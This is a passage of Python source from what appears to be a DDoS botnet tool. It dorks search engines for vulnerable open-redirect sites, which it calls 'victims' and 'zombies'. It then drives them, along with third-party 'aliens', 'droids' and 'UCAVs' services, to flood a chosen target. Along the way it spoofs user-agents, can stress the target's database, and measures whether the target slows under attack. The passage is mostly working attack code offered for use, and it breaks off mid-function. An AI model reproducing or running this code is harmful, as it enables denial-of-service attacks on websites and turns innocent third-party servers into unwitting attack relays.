            print("[Info] Web GUI login enabled for user(s): " + ", ".join(gui_auth.users.names()) + " (captcha + proof-of-work + password" + (" + TOTP" if any(gui_auth.users.has_totp(n) for n in gui_auth.users.names()) else "") + ")")
        elif gui_token:
            print("[Info] Web GUI token gate enabled (Bearer header or ?token=).")
        else:
            print("[Info] Web GUI first run: open http://127.0.0.1:%d to create your admin account (captcha + proof-of-work + password)." % port)
        if _exposed and not gui_no_auth:
            print("[Info] Web GUI bound to %s (reachable off-host) -- keep the login/token enabled." % host)
        elif _exposed and gui_no_auth:
            print("[Warning] Web GUI bound to %s with NO auth: an open attack console on the network." % host)
        try:
            webbrowser.open('http://127.0.0.1:%d' % port, new=1)
            tcpsock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            tcpsock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            tcpsock.bind((host,port))
            while True:
                tcpsock.listen(4)
                (clientsock, (ip, port)) = tcpsock.accept()
                newthread = ClientThread(ip, port, clientsock, token=gui_token, limiter=gui_limiter, auth=gui_auth)
                newthread.start()
        except (KeyboardInterrupt, SystemExit):
            sys.exit()

    def extract_dorks(self):
        # extract dorks from file (ex: 'dorks.txt')
        options = self.options
        dorks_path = options.dorks or self.dorks_file # L1: --sd <file> used to be ignored
        try:
            f = open(dorks_path)
            dorks = f.readlines()
            dorks = [ dork.replace('\n','') for dork in dorks ]
            f.close()
            if not dorks:
                if not options.autosearch:  # L1: `options` was undefined here -> NameError
                    print("[Error] [AI] [Control] Cannot retrieve [Dorks] from: '" + dorks_path + "' -> [Aborting!]\n")
                return
            else:
                return dorks
        except (OSError, TypeError, ValueError):
            if not options.autosearch:
                if os.path.exists(dorks_path) == True:
                    print("[Error] [AI] [Control] Cannot open [Dorks] from: '" + dorks_path + "' -> [Aborting!]\n")
                    return #sys.exit(2)
                else:
                    print("[Error] [AI] [Control] Cannot found [Dorks] from: '" + dorks_path + "' -> [Aborting!]\n")
                    return #sys.exit(2)
            else:
                return

    def _engine_query_string(self, dork):
        options = self.options
        if options.search:
            return options.search, 'instreamset:(url):"' + str(options.search) + '"'
        if options.dorks or options.autosearch:
            return dork, 'instreamset:(url):"' + str(dork) + '"'
        return dork, str(dork)

    def _engine_fetch(self, url, headers, timeout=10):
        options = self.options
        if options.proxy:
            self.proxy_transport(options.proxy)
        req = urllib.request.Request(url, None, headers)
        return urllib.request.urlopen(req, context=self.ctx, timeout=timeout).read().decode('utf-8', errors='replace')

    def _engine_failure_prompt(self, engine_name):
        options = self.options
        print('[Error] [AI] Unable to connect to: ' + engine_name + '\n')
        if options.allengines or options.autosearch:
            return False
        if not self.options.forceyes:
            r = input("[AI] Do you want to try a different search engine? (Y/n)")
        else:
            r = "Y"
        if r == "n" or r == "N":
            return False
        print("\nSearch engines available:")
        print('-'*25)
        for e in self.search_engines:
            print("+ "+e)
        print('-'*25)
        print("\nEx: ufonet -s 'page.php?url=' --se 'bing'")
        return False

    def _bing_decode(self, raw):
        raw = raw.replace('&amp;', '&')
        m = re.search(r'[?&]u=a1([^&]+)', raw)
        if not m:
            return raw
        token = m.group(1)
        try:
            b64 = token + '=' * ((4 - len(token) % 4) % 4)
            import base64 as _b
            return _b.urlsafe_b64decode(b64).decode('utf-8', errors='replace')
        except Exception:
            return raw

    def _yahoo_decode(self, raw):
        if 'RU=' in raw:
            piece = raw.rsplit('RU=', 1)[1]
            piece = piece.split('/RK=', 1)[0]
            return urllib.parse.unquote(piece)
        return raw

    def search_zombies(self, dork, zombies_found):
        options = self.options
        zombies = []
        if not options.engine:
            options.engine = 'duck'
        engine = options.engine
        sep, q = self._engine_query_string(dork)
        if options.num_results:
            try:
                num_results = int(options.num_results)
            except:
                print("[Info] [AI] You should specify an integer!... Using default value: 10\n")
                num_results = 10
        else:
            num_results = 10
        self.user_agent = random.choice(self.agents).strip()
        headers = {'User-Agent': self.user_agent, 'Referer': self.referer, 'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8', 'Accept-Language': 'en-US,en;q=0.5'}
        url_links = []
        if engine == 'bing':
            url = 'https://www.bing.com/search?' + urllib.parse.urlencode({'q': q, 'first': 0})
            if options.verbose:
                print("[Info] [AI] [DORKING] Query used: " + url)
                print("[Info] [AI] [DORKING] Max results: " + str(num_results) + "\n")
            try:
                req_reply = self._engine_fetch(url, headers)
            except Exception:
                self._engine_failure_prompt('bing'); return
            raw = re.findall(r'<a\s+class="tilk"[^>]*href="([^"]+)"', req_reply)
            if not raw:
                raw = re.findall(r'<h2><a[^>]+href="([^"]+)"[^>]*>', req_reply)
            url_links = [self._bing_decode(r) for r in raw]
        elif engine == 'duck':
            if options.verbose:
                print("[Info] [AI] [DORKING] Query used: ddgs.DDGS().text(" + repr(q) + ")")
                print("[Info] [AI] [DORKING] Max results: " + str(num_results) + "\n")
            try:
                DDGS = None
                try:
                    import warnings
                    with warnings.catch_warnings():
                        warnings.simplefilter('ignore')
                        from ddgs import DDGS as _DDGS
                        DDGS = _DDGS
                except ImportError:
                    pass
                if DDGS is None:
                    try:
                        import warnings
                        with warnings.catch_warnings():
                            warnings.simplefilter('ignore')
                            from duckduckgo_search import DDGS as _DDGS
                            DDGS = _DDGS
                    except ImportError:
                        from core._ensure import ensure
                        if ensure('ddgs', 'ddgs') is None:
                            self._engine_failure_prompt('duck'); return
                        from ddgs import DDGS as _DDGS
                        DDGS = _DDGS
                if options.proxy:
                    self.proxy_transport(options.proxy)
                attempt = 0
                req_reply = None
                while attempt < 3:
                    try:
                        req_reply = list(DDGS().text(q, safesearch='off', max_results=num_results))
                        break
                    except Exception as e:
                        attempt += 1
                        if 'Ratelimit' in str(e) or '202' in str(e):
                            if options.verbose:
                                print('[Info] [AI] [DORKING] duck ratelimited, retry ' + str(attempt) + '/3 after backoff...')
                            time.sleep(2 * attempt)
                            continue
                        raise
                if req_reply is None:
                    raise RuntimeError('duck: exhausted retries (ratelimit)')
            except Exception:
                self._engine_failure_prompt('duck'); return
            for r in req_reply:
                if isinstance(r, dict) and r.get('href'):
                    url_links.append(r['href'])
        elif engine == 'brave':
            url = 'https://search.brave.com/search?' + urllib.parse.urlencode({'q': q})
            if options.verbose:
                print("[Info] [AI] [DORKING] Query used: " + url)
                print("[Info] [AI] [DORKING] Max results: " + str(num_results) + "\n")
            try:
                req_reply = self._engine_fetch(url, headers)
            except Exception:
                self._engine_failure_prompt('brave'); return
            for pat in (r'<a\s+href="([^"]+)"[^>]*class="(?:h|result-header|snippet-title)"',
                        r'<a class="(?:h|result-header|snippet-title)"\s+href="([^"]+)"',
                        r'<a\s+href="(https?://[^"]+)"\s+rel="noopener'):
                url_links = re.findall(pat, req_reply)
                if url_links:
                    break
        elif engine == 'mojeek':
            url = 'https://www.mojeek.com/search?' + urllib.parse.urlencode({'q': q})
            if options.verbose:
                print("[Info] [AI] [DORKING] Query used: " + url)
                print("[Info] [AI] [DORKING] Max results: " + str(num_results) + "\n")
            try:
                req_reply = self._engine_fetch(url, headers)
            except Exception:
                self._engine_failure_prompt('mojeek'); return
            for pat in (r'<a class="ob"\s+href="([^"]+)"',
                        r'<a class="title"\s+href="([^"]+)"',
                        r'<a\s+href="(https?://[^"]+)"[^>]*class="title"'):
                url_links = re.findall(pat, req_reply)
                if url_links:
                    break
        elif engine == 'yahoo':
            url = 'https://search.yahoo.com/search?' + urllib.parse.urlencode({'p': q, 'b': 1})
            if options.verbose:
                print("[Info] [AI] [DORKING] Query used: " + url)
                print("[Info] [AI] [DORKING] Max results: " + str(num_results) + "\n")
            try:
                req_reply = self._engine_fetch(url, headers)
            except Exception:
                self._engine_failure_prompt('yahoo'); return
            for pat in (r'<a class="d-ib[^"]*"\s+href="([^"]+)"',
                        r'<h3 class="title"[^>]*>\s*<a\s+href="([^"]+)"',
                        r'<a\s+href="(https?://[^"]+RU=[^"]+)"'):
                raw = re.findall(pat, req_reply)
                if raw:
                    url_links = [self._yahoo_decode(r) for r in raw]
                    break
        elif engine == 'startpage':
            url = 'https://www.startpage.com/do/search?' + urllib.parse.urlencode({'query': q})
            if options.verbose:
                print("[Info] [AI] [DORKING] Query used: " + url)
                print("[Info] [AI] [DORKING] Max results: " + str(num_results) + "\n")
            try:
                req_reply = self._engine_fetch(url, headers)
            except Exception:
                self._engine_failure_prompt('startpage'); return
            for pat in (r'<a class="w-gl__result-title result-link"\s+href="([^"]+)"',
                        r'<a class="result-link"\s+href="([^"]+)"',
                        r'<a\s+href="([^"]+)"\s+class="result-link"'):
                url_links = re.findall(pat, req_reply)
                if url_links:
                    break
        elif engine == 'ecosia':
            url = 'https://www.ecosia.org/search?' + urllib.parse.urlencode({'q': q})
            if options.verbose:
                print("[Info] [AI] [DORKING] Query used: " + url)
                print("[Info] [AI] [DORKING] Max results: " + str(num_results) + "\n")
            try:
                req_reply = self._engine_fetch(url, headers)
            except Exception:
                self._engine_failure_prompt('ecosia'); return
            for pat in (r'<a class="result-title"\s+href="([^"]+)"',
                        r'<a\s+href="([^"]+)"[^>]*class="result__title"',
                        r'<a\s+data-test-id="result-link"\s+href="([^"]+)"'):
                url_links = re.findall(pat, req_reply)
                if url_links:
                    break
        elif engine in ('camofox', 'browser'):
            # headless anti-detection browser (camofox-browser REST server):
            # renders the SERP like a real user, which is the only reliable way
            # to dork Google/Bing once plain requests get bot-walled
            from .browser import Camofox, BrowserError
            browser_url = getattr(options, 'browser_url', '') or ''
            browser_key = getattr(options, 'browser_key', '') or ''
            if options.verbose:
                print("[Info] [AI] [DORKING] Query used: camofox.search_links(" + repr(q) + ")")
                print("[Info] [AI] [DORKING] Max results: " + str(num_results) + "\n")
            try:
                browser = Camofox(base_url=browser_url or None, access_key=browser_key)
                if not browser.healthy():
                    print("[Error] [AI] [DORKING] camofox-browser server not reachable at: '" + (browser_url or "http://127.0.0.1:9377") + "' -> [Exiting!]\n")
                    self._engine_failure_prompt('camofox'); return
                url_links = browser.search_links(q, engine=engine if engine == 'camofox' else 'google',
                                                 limit=num_results)
            except BrowserError as exc:
                print("[Error] [AI] [DORKING] camofox-browser failed (" + str(exc) + ") -> [Exiting!]\n")
                self._engine_failure_prompt('camofox'); return
        else:
            print('[Error] [AI] This search engine is not supported!\n')
            self._engine_failure_prompt(engine); return
        num = num_results
        total_results = 1
        for url in url_links:
            if int(num) < int(total_results):
                break
            total_results = total_results + 1
            url_link = urllib.parse.unquote(url)
            if getattr(options, 'google_redirect', False):
                # Google serves many results through /url?q=<real>: the zombie
                # to test is the q value, not the redirector itself
                from .browser import google_redirect_target
                _target = google_redirect_target(url_link)
                if _target:
                    url_link = _target
            url_link = url_link.rsplit(sep, 1)[0] + sep
            if 'href="' in url_link:
                url_link = url_link.rsplit('href="', 1)[1]
            if "instreamset" in url_link:
                url_link = ""
            if '" ' in url_link:
                url_link = url_link.rsplit('" ', 1)[1]
            if engine in url_link:
                url_link = ""
            if 'http' not in url_link:
                url_link = ""
            else:
                if url_link not in zombies and url_link+os.linesep not in zombies_found and url_link != "":
                    print('+Victim found: ' + url_link)
                    zombies.append(url_link)
        if len(zombies) == 0: # print dorking results
            print("[Info] [AI] NOT any NEW victim(s) found for this query!\n")
            if not options.dorks:
                if not options.autosearch:
                    if not self.options.forceyes:
                        return #sys.exit(2)
        self.total_possible_zombies = self.total_possible_zombies + len(zombies)
        print("")
        return zombies

    def check_nat(self):
        # check for NAT configuration
        options = self.options
        tor_reply = urllib.request.urlopen(self.check_tor_url).read().decode('utf-8') # check if TOR is enabled
        your_ip = tor_reply.split('<strong>')[1].split('</strong>')[0].strip()
        check_ip_service = None
        if not tor_reply or 'Congratulations' not in tor_reply:
            print("[Info] [AI] It seems that you are not using TOR to recieve data. -> [OK!]\n")
        else:
            print("[Error] [AI] You are using TOR as public IP... It's not possible to NAT! -> [Aborting!]\n")
            self.nat_error_flag = "ON"
            return #sys.exit(2)
        self.pub_ip = self._public_ip_via_dns()
        if self.pub_ip:
            check_ip_service = 'OpenDNS (208.67.222.222)'
        else:
            self.pub_ip = self._public_ip_via_http()
            check_ip_service = self.check_ip_service1
        if not self.pub_ip:
            print("[Error] [AI] Something wrong checking your public IP! -> [Exiting!]\n")
            self.nat_error_flag = "ON"
            return
        print(" + Public: " + self.pub_ip + " | "+check_ip_service+"\n")
        from core._dns_pool import random_dummy_host
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect((random_dummy_host(), 0))  # UDP connect doesn't send packets (black magic)
        self.local_ip = s.getsockname()[0]
        print(" + Local: " + self.local_ip + "\n")
        print('='*22 + '\n')

    def extract_ucavs(self):
        # extract ucavs from file [I/O delegated to core.roster; same messages]
        try:
            with open(self.ucavs_file):
                pass
        except FileNotFoundError:
            print("[Info] [AI] [Control] Cannot found [UCAVs] from: 'botnet/ucavs.txt' -> [Discarding!]")
            return
        except OSError:
            print("[Info] [AI] [Control] Cannot open [UCAVs] from: 'botnet/ucavs.txt' -> [Discarding!]")
            return
        ucavs = _roster.read_entries(self.ucavs_file)
        if not ucavs:
            print("[Info] [AI] [Control] Cannot retrieve [UCAVs] from: 'botnet/ucavs.txt' -> [Discarding!]")
            self.options.disableucavs = True
            return
        return ucavs

    def discarding_ucavs(self, ucav, ucavs):
        if ucav in self.discard_ucavs:
            ucavs.remove(ucav)
            if self.options.verbose:
                print(("[Info] [AI] [Control] [UCAVs] "+str(ucav)+" is not working! -> [Discarding!]"))
            self.ucavs_fail = self.ucavs_fail + 1 # add ucav fail to stats
        return ucavs

    def send_ucavs(self, ucavs):
        # extract external status checkers, perform a request and check results
        time.sleep(5) # aiming (multi-threading flow time compensation)
        if not self.options.disablepurge:
            if not ucavs: # return when not any working
                self.options.disableucavs = True
                return
        options = self.options
        target = self.options.target
        shuffle(ucavs) # shuffle ucavs order, each round :-)
        if not self.options.disablepurge:
            for ucav in ucavs:
                if not ucav.startswith('http'): # discarded inmediately
                    self.discard_ucavs.append(ucav)
                    self.num_discard_ucavs = self.num_discard_ucavs + 1
                ucavs = self.discarding_ucavs(ucav, ucavs) # check if ucav is failing for autobalance army
        if not self.options.disablepurge:
            if not ucavs: # return when not any working
                self.options.disableucavs = True
                return
        shuffle(ucavs) # shuffle ucavs order, each discarding check :-)
        for ucav in ucavs:
            self.user_agent = random.choice(self.agents).strip() # shuffle user-agent
            headers = {'User-Agent' : self.user_agent, 'Referer' : self.referer} # set fake user-agent and referer
            if target.startswith("http://"): # parse target for some checkers
                target = target.replace('http://','')
            elif target.startswith("https://"):
                target = target.replace('https://','')
            url = ucav + target
            t = urlparse(ucav)
            name_ucav = t.netloc
            if name_ucav == "":
                name_ucav = ucav
            if options.verbose:
                print(("[Info] [UCAVs] Sniping: " + url))
            try:
                if options.proxy: # set proxy
                    self.proxy_transport(options.proxy)
                if options.timeout: # set timeout
                    ucav_timeout = options.timeout
                else:
                    ucav_timeout = 5 
                if ucav_timeout < 1:
                    ucav_timeout = 5 
                req = urllib.request.Request(url, None, headers)
                target_reply = urllib.request.urlopen(req, context=self.ctx, timeout=ucav_timeout).read().decode('utf-8')
                self.ucavs_hit = self.ucavs_hit + 1 # add ucav hit to stats
            except:
                print("[Info] [UCAVs] " + name_ucav + " -> FAILED (cannot connect!)")
                if not self.options.disablepurge:
                    self.discard_ucavs.append(ucav)
                    self.num_discard_ucavs = self.num_discard_ucavs + 1
                self.ucavs_fail = self.ucavs_fail + 1 # add ucav fail to stats
                target_reply = ""
            if target_reply == "": # check for target's status resolved by [UCAVs]
                pass
            else:
                if not "is down" or not "looks down" or not "No info found for host" in target_reply: # parse external service for reply
                    print("[Info] [UCAVs] " + name_ucav + " -> Target is ONLINE! -> [Keep shooting!]")
                    self.num_is_up = self.num_is_up + 1 
                else:
                    print("[Info] [UCAVs] " + name_ucav + " -> Target looks OFFLINE! -> [Checking!]")
                    self.num_is_down = self.num_is_down + 1
            if self.options.verbose:
                print("[Info] [AI] [UCAVs] "+str(name_ucav)+" is returning...")
        self.extra_zombies_lock = False # [ARMY] have finished

    def extract_median(self, num_list):
        # extract median from a list of numbers
        import statistics
        int_num = []
        for num in num_list:
            num = float(num)
            int_num.append(num)            
        return statistics.median(int_num)

    def check_is_loading(self, target):
        # perform a broadband test (using GET) to analize target's reply to the traffic generated each round
        self.start = None
        self.stop = None
        print('\n---------')
        print("\n[Info] [AI] Scanning target to check for levels on defensive shields...\n")
        if target.endswith(""):
            target.replace("", "/")
        self.user_agent = random.choice(self.agents).strip() # shuffle user-agent
        headers = {'User-Agent' : self.user_agent, 'Referer' : self.referer} # set fake user-agent and referer
        try:
            req = urllib.request.Request(target, None, headers)
            if self.options.proxy: # set proxy
                self.proxy_transport(self.options.proxy)
            if self.options.timeout: # set timeout
                try:
                    timeout = int(self.options.timeout)
                except:
                    timeout = 5 
            else:
                timeout = 5 
            if timeout < 1:
                timeout = 5 
            self.start = time.time()
            target_reply = urllib.request.urlopen(req, context=self.ctx, timeout=timeout).read().decode('utf-8')
            header = urllib.request.urlopen(req, context=self.ctx).info()
            self.stop = time.time()
        except:
            print('[Info] [AI] Our scanner cannot connect to the target this round! -> [Skipping!]\n')
            return 
        try:
            s, size_name = self.convert_size(len(target_reply))
            self.loadcheck_size_list.append(s) # add record to size list
            size = '%s %s' % (s,size_name)
        except:
            size = "Error!"
        try:
            time_required = self.stop - self.start
            load = self.convert_time(time_required)
            self.loadcheck_load_list.append(load) # add record to load list
        except:
            load = "Error!"
        self.loadcheck_counter = self.loadcheck_counter + 1
        print(' -Total tests:', self.loadcheck_counter, "\n")
        if self.loadcheck_prev_size is not None and self.loadcheck_prev_load is not None:
            lsm = self.extract_median(self.loadcheck_size_list)
            if lsm is not None:
                self.loadcheck_size_median = str(lsm) + " " + size_name
            else:
                self.loadcheck_size_median = None
            llm = self.extract_median(self.loadcheck_load_list)
            if llm is not None:
                self.loadcheck_load_median = str(llm) + " seconds"
            else:
                self.loadcheck_load_median = None
            if self.loadcheck_counter == 2: # first round
                print('   -Bytes in (first round)    :', self.loadcheck_first_size)
                print('   -Bytes in (this round)     :', size)
                if self.loadcheck_size_median is not None:
                    print('   -Bytes in (median)         :', self.loadcheck_size_median)
                print(' ----')
                print('   -Load time (first round)   :', self.loadcheck_first_load, "seconds")
                print('   -Load time (this round)    :', load, "seconds")
                if self.loadcheck_load_median is not None:
                    print('   -Load time (median)        :', self.loadcheck_load_median, "\n")
                else:
                    print("\n")
                self.loadcheck_size_max = None
                self.loadcheck_size_min = None
                self.loadcheck_load_max = None
                self.loadcheck_load_min = None
            elif self.loadcheck_counter > 2: # rest of rounds
                lsmax = max(self.loadcheck_size_list)
                if lsmax is not None:
                    self.loadcheck_size_max = str(lsmax) + " " + size_name
                else:
                    self.loadcheck_size_max = None
                lsmin = min(self.loadcheck_size_list)
                if lsmin is not None:
                    self.loadcheck_size_min = str(lsmin) + " " + size_name
                else:
                    self.loadcheck_size_min = None
                llmax = max(self.loadcheck_load_list)
                if llmax is not None:
                    self.loadcheck_load_max = str(llmax) + " seconds"
                else:
                    self.loadcheck_load_max = None
                llmin = min(self.loadcheck_load_list)
                if llmin is not None:
                    self.loadcheck_load_min = str(llmin) + " seconds"
                else:
                    self.loadcheck_load_min = None
                print('   -Bytes in (first round)    :', self.loadcheck_first_size)
                print('   -Bytes in (previous round) :', self.loadcheck_prev_size)
                print('   -Bytes in (this round)     :', size)
                if self.loadcheck_size_max is not None:
                    print('   -Bytes in (max)            :', self.loadcheck_size_max)
                if self.loadcheck_size_min is not None:
                    print('   -Bytes in (min)            :', self.loadcheck_size_min)
                if self.loadcheck_size_median is not None:
                    print('   -Bytes in (median)         :', self.loadcheck_size_median)
                print(' ----')
                print('   -Load time (first round)   :', self.loadcheck_first_load, "seconds")
                print('   -Load time (previous round):', self.loadcheck_prev_load, "seconds")
                print('   -Load time (this round)    :', load, "seconds")
                if self.loadcheck_load_max is not None:
                    print('   -Load time (max)           :', self.loadcheck_load_max)
                if self.loadcheck_load_min is not None:
                    print('   -Load time (min)           :', self.loadcheck_load_min)
                if self.loadcheck_load_median is not None:
                    print('   -Load time (median)        :', self.loadcheck_load_median, "\n")
                else:
                    print("\n")
            if self.loadcheck_prev_load < load: # target is loading more slowly
                print("[Info] [AI] [Scanner] Target is serving the content more slowly this round! ;-) -> [Keep shooting!]\n")
            elif self.loadcheck_prev_load == load: # inmutable target
                print("[Info] [AI] [Scanner] Attack is not having any effect on your target this round... -> [Keep shooting!]\n")
            elif self.loadcheck_prev_load > load: # is target defending?
                print("[Info] [AI] [Scanner] Target is loading this round faster than the previous one! -> DETECTED: [PROXY CACHE!!]\n")
        else:
            print('   -Bytes in (this round) :', size)
            print('   -Load time (this round):', load, "seconds\n")
            self.loadcheck_first_size = size
            self.loadcheck_first_load = load
            self.loadcheck_size_median = None
            self.loadcheck_load_median = None
            self.loadcheck_size_max = None
            self.loadcheck_size_min = None
            self.loadcheck_load_max = None
            self.loadcheck_load_min = None
        self.loadcheck_prev_size = size # record previous size
        self.loadcheck_prev_load = load # record previous load

    def convert_size(self, size):
        if (size == 0):
            return '0 B'
        size_name = ("B", "KB", "MB", "GB", "TB", "PB", "EB", "ZB", "YB")
        i = int(math.floor(math.log(size,1024)))
        p = math.pow(1024,i)
        s = round(size/p,2)
        return s, size_name[i]

    def convert_time(self, time):
        return '%.2f' % time

    def discarding_zombies(self, zombie, zombies):
        if zombie in self.discardzombies:
            zombies.remove(zombie)
            if self.options.verbose:
                print(("[Info] [AI] [Control] [Zombies] "+str(zombie)+" is not working! -> [Discarding!]"))
        return zombies

    def send_zombies(self, zombies):
        # send Open Redirect zombies
        time.sleep(1) # aiming (multi-threading flow time compensation)
        if not self.options.disablepurge:
            if not zombies:
                self.empty_zombies = True
                return
        if self.options.verbose:
            print("[Info] [AI] [Control] Deploying [Zombies] with 'maser-melee' weapons...")
        options = self.options
        target = self.options.target
        self._ensure_dialer() # A1/A4: bounded pool (+ optional --rps budget)
        shuffle(zombies) # shuffle zombies order, each round :-)
        if not self.options.disablepurge:
            for zombie in zombies: # check if zombie is failing for autobalance army
                if not zombie.startswith('http'): # discarded inmediately
                    self.discardzombies.append(zombie)
                    self.num_discard_zombies = self.num_discard_zombies + 1
                zombies = self.discarding_zombies(zombie, zombies)
        if not self.options.disablepurge:
            if not zombies: # return when not any working
                self.empty_zombies = True
                return
        for zombie in zombies:
            t = urlparse(zombie)
            name_zombie = t.netloc
            if name_zombie == "":
                name_zombie = zombie
            if not self.options.attackme:
                print("[Info] [Zombies] Attacking from: " + name_zombie)
            else: # on attackme, target url is dynamic -> http://public_ip:port/hash|zombie
                self.mothership_hash = random.getrandbits(128) # generating random evasion hash  
                target = "http://" + str(self.pub_ip) + ":" + self.port + "/"+ str(self.mothership_hash) + "|" + zombie
                self.options.target = target
                print("[Info] [Zombies] Attacking: " + str(self.pub_ip) + ":" + self.port + " -> [LAN]" + self.local_ip + ":" + self.port)
                print("[Info] [Zombies] Payload: " + target)
                print('='*55, "\n")
            self.user_agent = random.choice(self.agents).strip() # shuffle user-agent
            if not options.target.startswith('http'):
                if options.forcessl:
                    options.target = "https://" + options.target
                else:
                    options.target = "http://" + options.target
            self.attack_mode = True
            try:
                if options.verbose:
                    print("[Info] [Zombies] Sniping: " + options.target)
                # A1: one bounded pool for the whole run (was: one raw thread
                # per zombie per round + a sleep-loop throttle)
                self._queue_zombie(zombie)
                if self.options.dbstress: # try to stress db on target by using vulnerable Open Redirect web servers
                    self.db_flash = self.db_flash + 1
                    stress = self.stressing(target, zombie)
            except Exception:
                print("[Info] [Zombies] " + zombie + " -> FAILED (cannot connect!)")
                self.total_zombies_failed_connection = self.total_zombies_failed_connection + 1 # used to manage threading pool
                if not self.options.disablepurge:
                    self.discardzombies.append(zombie)
                    self.num_discard_zombies = self.num_discard_zombies + 1
            if self.options.verbose:
                print("[Info] [AI] [Zombies] "+str(name_zombie)+" is returning...")
            self.attack_mode = False

    def discarding_aliens(self, alien, aliens):
        if alien in self.discard_aliens:
            aliens.remove(alien)
            if self.options.verbose:
                print(("[Info] [AI] [Control] [Aliens] "+str(alien)+" is not working! -> [Discarding!]"))
            self.aliens_fail = self.aliens_fail + 1 # add fail to aliens stats
        return aliens

    def send_aliens(self, aliens):
        # extract external web abuse services urls (POST) and perform requests against target
        time.sleep(2) # aiming (multi-threading flow time compensation)
        if not self.options.disablepurge:
            if not aliens: # return when not any working
                self.options.disablealiens = True
                return
        target = self.options.target
        options = self.options
        shuffle(aliens) # shuffle aliens 
        if not self.options.disablepurge:
            for alien in aliens:
                if not alien.startswith('http'): # discarded inmediately
                    self.discard_aliens.append(alien)
                    self.num_discard_aliens = self.num_discard_aliens + 1
                aliens = self.discarding_aliens(alien, aliens) # check if alien is failing for autobalance army
        if not self.options.disablepurge:
            if not aliens: # return when not any working
                self.options.disablealiens = True
                return
        shuffle(aliens) # shuffle aliens order, each discarding check :-)
        for alien in aliens:
            name_alien = None
            if "$POST" in alien: # extract alien/parameters -> search for $POST delimiter on 'aliens.txt' file
                regex_alien = re.compile('{}(.*){}'.format(re.escape(''), re.escape(';$POST'))) # regex magics
                pattern_alien = re.compile(regex_alien)
                alien_url = re.findall(pattern_alien, alien) # HTTP POST url for submit data
                regex_param = re.compile('{}(.*){}'.format(re.escape('$POST;'), re.escape(''))) # regex magics
                pattern_param = re.compile(regex_param)
                param = re.findall(pattern_param, alien) # HTTP POST params to submit
                for u in alien_url:
                    url = u # ex: POST -> path/submit.php
                try:
                    t = urlparse(url)
                except:
                    pass
                name_alien = t.netloc
                if name_alien == "":
                    name_alien = alien
                print("[Info] [Aliens] Attacking from: " + name_alien)
                for p in param:
                    param_target = {p : target} # ex POST -> url=target
                    param_target = urllib.parse.urlencode(param_target)
                try:
                    if options.verbose:
                        print("[Info] [Aliens] Sniping: " + url + " - POST:", param_target)
                    if options.proxy: # set proxy
                        self.proxy_transport(options.proxy)
                    if self.options.timeout: # set timeout
                        try:
                            alien_timeout = int(self.options.timeout)
                        except:
                            alien_timeout = 5 
                    else:
                        alien_timeout = 5 
                    if alien_timeout < 1:
                        alien_timeout = 5 
                    req = urllib.request.Request(url, param_target.encode('utf-8'))
                    rsp = urllib.request.urlopen(req, context=self.ctx, timeout=alien_timeout)
                    self.aliens_hit = self.aliens_hit + 1 # add hit to aliens stats
                except Exception:
                    print("[Info] [Aliens] " + name_alien + " -> FAILED (cannot connect!)")
                    self.aliens_fail = self.aliens_fail + 1 # add fail to aliens stats
                    if not self.options.disablepurge:
                        self.discard_aliens.append(alien)
                        self.num_discard_aliens = self.num_discard_aliens + 1
            else:
                print(("[Info] [Aliens] "+str(alien)+" -> FAILED (invalid alien!)"))
                self.aliens_fail = self.aliens_fail + 1 # add fail to aliens stats
                if not self.options.disablepurge:
                    self.discard_aliens.append(alien)
                    self.num_discard_aliens = self.num_discard_aliens + 1
            if self.options.verbose:
                if name_alien:
                    print("[Info] [AI] [Aliens] "+str(name_alien)+" is returning...")
                else:
                    print("[Info] [AI] [Aliens] "+str(alien)+" is returning...")

        if self.options.disabledroids and self.options.disablerpcs and self.options.disableucavs:
            self.extra_zombies_lock = False # [ARMY] have finished

    def extract_aliens(self):
        # extract aliens from file [I/O delegated to core.roster; same messages]
        try:
            with open(self.aliens_file):
                pass
        except FileNotFoundError:
            print("[Info] [AI] [Control] Cannot found [Aliens] from: 'botnet/aliens.txt' -> [Discarding!]")
            return
        except OSError:
            print("[Info] [AI] [Control] Cannot open [Aliens] from: 'botnet/aliens.txt' -> [Discarding!]")
            return
        aliens = _roster.read_entries(self.aliens_file)
        if not aliens:
            print("[Info] [AI] [Control] Cannot retrieve [Aliens] from: 'botnet/aliens.txt' -> [Discarding!]")
            self.options.disablealiens = True
            return
        return aliens

    def discarding_droids(self, droid, droids):
        if droid in self.discard_droids:
            droids.remove(droid)
            if self.options.verbose:
                print(("[Info] [AI] [Control] [Droids] "+str(droid)+" is not working! -> [Discarding!]"))
            self.droids_fail = self.droids_fail + 1 # add fail to droids stats
        return droids

    def send_droids(self, droids):
        # extract external web abuse services urls (GET) and perform requests against target
        time.sleep(3) # aiming (multi-threading flow time compensation)
        if not self.options.disablepurge:
            if not droids: # return when not any working
                self.options.disabledroids = True
                return
        target = self.options.target
        try:
            target = urllib.parse.unquote(target).decode('utf8') # parte urlencoding
        except:
            target = urllib.parse.unquote(target)
        if target.startswith('http://'): # remove http
            target = target.replace('http://', '')
        if target.startswith('https://'):
            target = target.replace('https://', '') # remove https
        options = self.options
        shuffle(droids) # shuffle droids
        if not self.options.disablepurge:
            for droid in droids:
                if not droid.startswith('http'): # discarded inmediately
                    self.discard_droids.append(droid)
                    self.num_discard_droids = self.num_discard_droids + 1
                droids = self.discarding_droids(droid, droids) # check if droid is failing for autobalance army
        if not self.options.disablepurge:
            if not droids: # return when not any working
                self.options.disabledroids = True
                return
        shuffle(droids) # shuffle droids order, each discarding check :-)
        for droid in droids:
            name_droid = None
            if "$TARGET" in droid: # replace droid/parameter for target
                url = droid.replace("$TARGET", target)
                t = urlparse(url)
                name_droid = t.netloc
                if name_droid == "":
                    name_droid = droid
                print("[Info] [Droids] Attacking from: " + name_droid)
                self.user_agent = random.choice(self.agents).strip() # shuffle user-agent 
                headers = {'User-Agent' : self.user_agent, 'Content-type' : "application/x-www-form-urlencoded", 'Referer' : self.referer, 'Connection' : 'keep-alive'} # set fake headers
                try:
                    if options.proxy: # set proxy
                        self.proxy_transport(options.proxy)
                    if self.options.timeout: # set timeout
                        try:
                            droid_timeout = int(self.options.timeout)
                        except:
                            droid_timeout = 5
                    else:
                        droid_timeout = 5
                    if droid_timeout < 1:
                        droid_timeout = 5 
                    req = urllib.request.Request(url, None, headers)
                    rsp = urllib.request.urlopen(req, context=self.ctx, timeout=droid_timeout)
